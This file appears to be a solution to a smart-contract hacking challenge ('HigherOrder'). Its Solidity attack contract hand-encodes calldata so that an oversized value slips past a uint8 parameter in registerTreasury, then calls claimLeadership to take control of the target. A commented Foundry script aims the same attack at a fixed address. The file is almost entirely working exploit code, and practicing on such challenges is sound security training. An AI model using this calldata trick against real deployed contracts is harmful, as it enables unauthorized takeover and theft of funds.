// SPDX-License-Identifier: MIT
pragma solidity 0.6.12;

import {HigherOrder} from "z_levels/HigherOrder.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";


// contract HigherOrderScript{

//     HigherOrder public ho = HigherOrder(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external {
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));


//         bytes4 function_selector = bytes4(keccak256("registerTreasury(uint8)"));
//         bytes32 number = bytes32(type(uint256).max);
//         bytes memory data = abi.encodePacked(function_selector,number);
//         (bool success,) = ho.call(data);
//         require(success, "Call Failed!!");

//         ho.claimLeadership();
//         vm.stopBroadcast();
//     }
// }


contract HigherOrderHack {

    HigherOrder ho;

    constructor(address _target) public {
        ho = HigherOrder(_target);
    }

    function attack() external {

        bytes4 function_selector = bytes4(keccak256("registerTreasury(uint8)"));
        bytes32 number = bytes32(type(uint256).max);
        bytes memory data = abi.encodePacked(function_selector,number);
        (bool success,) = address(ho).call(data);
        require(success, "Call Failed!!");
        ho.claimLeadership();       
    }

    function getTreasury() external view returns(uint256){
        return ho.treasury();
    }
}